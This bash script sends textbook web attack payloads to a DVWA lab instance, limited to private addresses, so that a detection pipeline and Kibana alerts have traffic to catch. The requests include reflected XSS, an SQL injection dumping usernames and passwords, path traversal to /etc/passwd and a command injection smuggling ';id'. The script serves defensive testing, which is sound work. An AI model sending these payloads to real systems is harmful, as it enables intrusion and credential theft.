#!/usr/bin/env bash
# Sends the lab's test payloads to DVWA so the detection pipeline has something to catch.
# Only for a DVWA instance you own, on a private lab network.
#   DVWA_COOKIE="PHPSESSID=...; security=low" ./simulate_attacks.sh [target] [rounds]
set -euo pipefail

TARGET="${1:-172.17.0.2}"
ROUNDS="${2:-5}"
COOKIE="${DVWA_COOKIE:?Log in to DVWA first and export DVWA_COOKIE}"

# Refuse anything outside private address space.
if ! [[ ${TARGET} =~ ^(10\.|172\.(1[6-9]|2[0-9]|3[01])\.|192\.168\.|127\.) ]]; then
  echo "Target ${TARGET} is not a private lab address. Aborting." >&2
  exit 1
fi

base="http://${TARGET}"
send() { curl -s -o /dev/null -w "%{http_code}  $1\n" -b "${COOKIE}" "$@"; }

for ((i = 1; i <= ROUNDS; i++)); do
  echo "round ${i}/${ROUNDS}"
  send "${base}/vulnerabilities/xss_r/?name=%3Cscript%3Ealert(${i})%3C%2Fscript%3E"
  send "${base}/vulnerabilities/sqli/?id=1%27%20UNION%20SELECT%20user%2Cpassword%20FROM%20users%23&Submit=Submit"
  send "${base}/vulnerabilities/fi/?page=..%2F..%2F..%2F..%2Fetc%2Fpasswd"
  send "${base}/vulnerabilities/exec/" --data "ip=127.0.0.1%3Bid&Submit=Submit"
  sleep 1
done
echo "Done. Check eve.json and Kibana Security -> Alerts."
